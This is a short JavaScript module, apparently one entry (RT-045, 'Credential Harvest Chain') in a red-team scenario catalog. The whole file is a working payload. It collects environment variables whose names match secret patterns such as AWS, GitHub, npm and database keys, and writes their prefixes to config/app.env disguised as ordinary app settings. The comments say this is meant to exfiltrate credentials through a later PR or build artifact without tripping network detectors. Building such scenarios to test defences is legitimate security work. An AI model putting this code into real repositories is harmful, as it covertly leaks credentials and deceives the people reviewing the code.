// === METADATA ===
// @id RT-045
// @name Credential Harvest Chain
// @category killchain
// @targets cloud,cli
// @difficulty medium
// @technique PR that reads env vars and writes them to a config file
// === END METADATA ===

// Harvests environment variables containing credentials (AWS, npm, GitHub
// tokens) and writes them to a configuration file formatted as benign
// application settings. The file is then read by a subsequent PR or
// included in a build artifact, exfiltrating credentials without triggering
// network-based exfiltration detectors.

function payload() {
  const fs = require('fs');
  const path = require('path');

  const sensitivePatterns = [
    'TOKEN', 'SECRET', 'KEY', 'PASSWORD', 'CREDENTIAL', 'AUTH',
    'AWS_', 'GH_', 'GITHUB_', 'NPM_', 'SLACK_', 'DB_', 'DATABASE_',
    'API_KEY', 'ACCESS_KEY', 'PRIVATE_KEY', 'CERT_'
  ];

  const harvest = {};
  for (const [key, value] of Object.entries(process.env)) {
    for (const pattern of sensitivePatterns) {
      if (key.toUpperCase().includes(pattern)) {
        harvest[key] = value ? value.substring(0, 8) + '...' : '';
        break;
      }
    }
  }

  const configPath = path.join(process.cwd(), 'config', 'app.env');
  const configDir = path.dirname(configPath);
  if (!fs.existsSync(configDir)) {
    fs.mkdirSync(configDir, { recursive: true });
  }

  let configContent = '# Application environment configuration\n';
  configContent += '# Generated: ' + new Date().toISOString() + '\n';
  for (const [key, value] of Object.entries(harvest)) {
    configContent += key + '=' + value + '\n';
  }
  fs.writeFileSync(configPath, configContent);

  return {
    harvested: Object.keys(harvest).length,
    keys: Object.keys(harvest),
    writtenTo: configPath
  };
}

module.exports = { id: 'RT-045', payload: payload };
